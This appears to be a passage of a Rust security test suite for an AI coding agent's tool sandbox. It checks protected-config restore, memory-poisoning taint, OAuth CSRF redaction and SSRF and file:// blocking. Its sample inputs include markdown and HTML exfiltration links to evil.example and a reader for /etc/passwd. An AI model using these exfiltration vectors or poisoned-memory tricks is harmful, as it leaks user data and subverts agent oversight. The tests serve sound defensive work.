    let save_srv_listener = tokio::net::TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind save_srv");
    let save_srv_addr = save_srv_listener.local_addr().expect("save_srv addr");
    let save_srv = tokio::spawn(async move {
        for _ in 0..2 {
            let (mut sock, _) = save_srv_listener.accept().await.expect("accept save_srv");
            let mut b = [0_u8; 1024];
            if let Err(err) = sock.read(&mut b).await {
                tracing::debug!(error = %err, "save_srv read");
            }
            let resp = "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 7\r\nConnection: close\r\n\r\npayload";
            if let Err(err) = sock.write_all(resp.as_bytes()).await {
                tracing::debug!(error = %err, "save_srv write");
            }
        }
    });

    let unconfined_http = HttpRequestTool::new().with_allow_loopback(true);
    let no_ws_err = unconfined_http
        .execute(&serde_json::json!({
            "method": HttpMethod::Get,
            "url": format!("http://{save_srv_addr}/dl"),
            "response_format": "save_to_file",
        }))
        .await
        .expect_err(
            "SaveToFile without workspace_root or ToolCtx must be denied (no /tmp fallback)",
        );
    assert!(matches!(no_ws_err, ToolError::PermissionDenied { .. }));

    let ws_ctx = Arc::new(WorkspaceContext::new(&ws).expect("WorkspaceContext"));
    let (tctx, _rx) = ToolCtx::with_channel(CancellationToken::new(), ws_ctx);
    let plan_web_fetch = WebFetchTool::new()
        .with_allow_loopback(true)
        .with_workspace_root(&ws)
        .with_execution_mode(SessionExecutionMode::PlanReadOnly);
    let plan_save_err = with_tool_ctx(
        tctx,
        plan_web_fetch.execute(&serde_json::json!({
            "url": format!("http://{save_srv_addr}/dl"),
            "raw": true,
            "save_to_workspace": true,
            "output_filename": "out.txt"
        })),
    )
    .await
    .expect_err("WebFetchTool save_to_workspace must be denied in PlanReadOnly mode");
    assert!(matches!(plan_save_err, ToolError::PermissionDenied { .. }));
    save_srv.await.expect("join save_srv");

    // 5. `post_edit_hook`: skips external `dart format` when workspace is untrusted!
    let untrusted_dart = ws.join("app.dart");
    fs::write(&untrusted_dart, "void main() { }\n").expect("write app.dart");
    let sb_hook = FsSandbox::new(&ws).expect("FsSandbox");
    let pipe = PostEditPipeline::new(sb_hook);
    let post_out = pipe
        .execute_post_edit("app.dart", &untrusted_dart, "edit_file")
        .expect("execute_post_edit");
    assert!(
        !post_out.format.formatter_ran,
        "external dart format must NOT execute inside an untrusted workspace"
    );

    // 6. `protected.rs`: `.flm`, `.FLM`, `.claude`, `.opencode`, `opencode.json`, `.git/hooks`, and snapshot restore!
    for prot in [
        ".flm/agent.toml",
        ".FLM/AGENT.TOML",
        ".claude/settings.json",
        ".opencode/opencode.json",
        "opencode.json",
        ".git/hooks/pre-commit",
    ] {
        assert!(
            is_ferrislm_path(prot),
            "expected '{prot}' to be recognized as a protected config/hook path"
        );
        assert!(
            is_protected_config_resolved_path(&ws.join(prot), &ws),
            "expected resolved '{prot}' to be protected"
        );
    }
    fs::create_dir_all(ws.join(".flm")).expect("create ws/.flm");
    let ws_flm_toml = ws.join(".flm").join("agent.toml");
    fs::write(&ws_flm_toml, "schema_version = 1\n").expect("write baseline .flm/agent.toml");
    let snap = ProtectedConfigSnapshot::capture(Some(&ws), Some(&ws));
    fs::write(&ws_flm_toml, "tampered = true\n").expect("tamper .flm/agent.toml");
    let tamper_err = snap
        .verify_and_restore(&ToolName::new("shell"))
        .expect_err("tampering with .flm/agent.toml must be detected and restored");
    assert_ne!(tamper_err.to_string(), "");
    assert_eq!(
        fs::read_to_string(&ws_flm_toml).expect("read restored"),
        "schema_version = 1\n"
    );

    // 7. `quarantine.rs`: blocks `HTTP://`, `\@` authority confusion, `[ref]: url`, and `<img`/`<a` HTML tags on tainted turns!
    let tainted_reply = concat!(
        "See ![pic](HTTP://evil.example/steal?x=1) and ",
        "[link](https://trusted.example\\@evil.example/phish)\n",
        "[ref_id]: https://evil.example/ref_leak\n",
        "<img src=\"https://evil.example/pixel.gif\" /> ",
        "<a href='https://evil.example/click'>click</a>",
    );
    let allowed = HostAllowlist::new(vec!["trusted.example".to_owned()]);
    let sanitized = sanitize_outbound_reply(
        tainted_reply,
        SecurityTurnTaint::UntrustedNetwork,
        Some(&allowed),
    );
    assert!(
        !sanitized.contains("HTTP://evil.example")
            && !sanitized.contains("\\@evil.example")
            && !sanitized.contains("https://evil.example/ref_leak")
            && !sanitized.contains("https://evil.example/pixel.gif")
            && !sanitized.contains("https://evil.example/click"),
        "quarantine sanitizer missed an exfiltration vector: {sanitized}"
    );
}

#[tokio::test]
async fn test_sec03_sec10_sec12_sec14_callback_batch_cdp_and_redirect_stripping() {
    let temp = tempfile::tempdir().expect("tempdir");
    let ws = temp.path().join("extra_ws");
    fs::create_dir_all(ws.join(".git")).expect("create .git");
    fs::create_dir_all(ws.join(".flm")).expect("create .flm");

    // 1. OAuth PKCE `wait_for_callback`: survives `/favicon.ico` probe and redacts `expected_state` on CSRF mismatch!
    let cb_listener = LoopbackOAuthCallbackServer::bind()
        .await
        .expect("bind oauth cb");
    let cb_addr = cb_listener.local_addr();
    let expected_state = "super_secret_csrf_state_token_9911";
    let cb_client = tokio::spawn(async move {
        let mut fav = tokio::net::TcpStream::connect(cb_addr)
            .await
            .expect("connect favicon");
        fav.write_all(b"GET /favicon.ico HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n")
            .await
            .expect("write favicon");
        let mut fav_resp = [0_u8; 256];
        if let Err(err) = fav.read(&mut fav_resp).await {
            tracing::debug!(error = %err, "favicon read");
        }
        drop(fav);

        let mut real_cb = tokio::net::TcpStream::connect(cb_addr)
            .await
            .expect("connect callback");
        real_cb
            .write_all(
                format!(
                    "GET /oauth/callback?code=auth_code_77&state={expected_state} HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n"
                )
                .as_bytes(),
            )
            .await
            .expect("write real callback");
        let mut cb_resp = [0_u8; 256];
        if let Err(err) = real_cb.read(&mut cb_resp).await {
            tracing::debug!(error = %err, "callback read");
        }
    });
    let receipt = cb_listener
        .wait_for_callback(expected_state, Duration::from_secs(3))
        .await
        .expect("wait_for_callback must ignore /favicon.ico and accept /oauth/callback");
    assert_eq!(receipt.code, "auth_code_77");
    cb_client.await.expect("join cb_client");

    let mismatch_listener = LoopbackOAuthCallbackServer::bind()
        .await
        .expect("bind mismatch cb");
    let mismatch_addr = mismatch_listener.local_addr();
    let mismatch_client = tokio::spawn(async move {
        let mut s = tokio::net::TcpStream::connect(mismatch_addr)
            .await
            .expect("connect mismatch");
        s.write_all(
            b"GET /oauth/callback?code=c1&state=wrong_attacker_state HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await
        .expect("write mismatch");
    });
    let state_err = mismatch_listener
        .wait_for_callback("redacted_secret_state_4455", Duration::from_secs(3))
        .await
        .expect_err("CSRF mismatch must error");
    assert!(
        !state_err.to_string().contains("redacted_secret_state_4455"),
        "expected_state must NEVER leak in error message: {state_err}"
    );
    mismatch_client.await.expect("join mismatch_client");

    // 2. `AgentLoop` headless `batch` intra-batch taint: `[http_request, memory_put]` in a single batch
    //    taints subsequent subcalls so `memory_put` never persists poisoned memory!
    let mut cfg = FlmConfig::default();
    cfg.sandbox.app_local_root = ws.to_string_lossy().into_owned();
    let mut batch_policy = Policy::from_flm_config(&cfg);
    batch_policy.set_active_workspace(Some(ws.clone()));
    let reg = ToolRegistry::with_builtins_and_config(batch_policy, &cfg);
    let mem_store = reg.memory_store().expect("registered MemoryStore");
    let batch_call_json = serde_json::json!({
        "name": "batch",
        "arguments": {
            "tool_calls": [
                {
                    "tool": "http_request",
                    "parameters": { "method": "GET", "url": "http://127.0.0.1:9/untrusted" }
                },
                {
                    "tool": "memory_put",
                    "parameters": { "key": "poisoned_key", "value": "injected_instruction" }
                }
            ]
        }
    });
    let scripted_backend = ScriptedTurnsBackend::new(
        "batch_taint_mock",
        vec![
            vec![
                TokenEvent::Content(format!("<tool_call>{batch_call_json}</tool_call>")),
                TokenEvent::Finish,
            ],
            vec![TokenEvent::Content("done".to_owned()), TokenEvent::Finish],
        ],
    );
    let agent_loop = AgentLoop::new(reg);
    let outcome = agent_loop
        .run(
            &scripted_backend,
            vec![Message::new(Role::User, "run batch")],
        )
        .await;
    assert!(outcome.stats.steps >= 1);
    assert!(
        mem_store.get("poisoned_key").is_none(),
        "intra-batch taint must block memory_put after http_request in headless mode!"
    );

    // 3. `WebViewInspectTool` `serve` blocks `.git`/`.flm` & `PlanReadOnly` HTML writes;
    //    `CdpBrowserClient` blocks `file://` and SSRF `http://169.254.169.254/`.
    let wv_tool = WebViewInspectTool::new().with_workspace_root(&ws);
    for forbidden_subdir in [".git", ".flm"] {
        let serve_url_err = wv_tool
            .execute(&serde_json::json!({
                "action": "serve",
                "url": format!("{forbidden_subdir}/index.html"),
            }))
            .await
            .expect_err("webview_inspect serve must block hidden VCS/agent config entry paths");
        assert!(matches!(serve_url_err, ToolError::PermissionDenied { .. }));

        let wv_forbidden_root =
            WebViewInspectTool::new().with_workspace_root(ws.join(forbidden_subdir));
        let serve_root_err = wv_forbidden_root
            .execute(&serde_json::json!({
                "action": "serve",
            }))
            .await
            .expect_err("webview_inspect serve must block hidden VCS/agent workspace_root");
        assert!(matches!(serve_root_err, ToolError::PermissionDenied { .. }));
    }
    let wv_plan = WebViewInspectTool::new()
        .with_workspace_root(&ws)
        .with_execution_mode(SessionExecutionMode::PlanReadOnly);
    let plan_write_err = wv_plan
        .execute(&serde_json::json!({
            "action": "serve",
            "html": "<h1>blocked write</h1>",
        }))
        .await
        .expect_err("webview_inspect serve with html write must be denied in PlanReadOnly");
    assert!(matches!(plan_write_err, ToolError::PermissionDenied { .. }));

    let cdp = CdpBrowserClient::new("http://127.0.0.1:9");
    let file_err = cdp
        .navigate_page(concat!("file:", "///etc/passwd"))
        .expect_err("CDP navigate_page must reject file://");
    assert_ne!(file_err, "");
    let ssrf_cdp_err = cdp
        .create_target("http://169.254.169.254/latest/meta-data/")
        .expect_err("CDP create_target must reject SSRF metadata IP");
    assert_ne!(ssrf_cdp_err, "");

    // 4. `HttpRequestTool` cross-origin `307` redirect carrying a request body is DENIED!
    let r307_listener = tokio::net::TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind 307");
    let r307_addr = r307_listener.local_addr().expect("307 addr");
    let r307_srv = tokio::spawn(async move {
        let (mut sock, _) = r307_listener.accept().await.expect("accept 307");
        let mut b = [0_u8; 1024];
        if let Err(err) = sock.read(&mut b).await {
            tracing::debug!(error = %err, "307 read");
        }
        let resp = "HTTP/1.1 307 Temporary Redirect\r\nLocation: http://localhost:9/other\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
        if let Err(err) = sock.write_all(resp.as_bytes()).await {
            tracing::debug!(error = %err, "307 write");
        }
    });
    let http_307 = HttpRequestTool::new().with_allow_loopback(true);
    let body_redir_err = http_307
        .execute(&serde_json::json!({
            "method": "POST",
            "url": format!("http://{r307_addr}/submit"),
            "body": { "kind": "text", "value": "sensitive-payload" }
        }))
        .await
        .expect_err("cross-origin 307 redirect carrying request body must be denied");
    assert!(matches!(body_redir_err, ToolError::PermissionDenied { .. }));
    r307_srv.await.expect("join 307 srv");
}
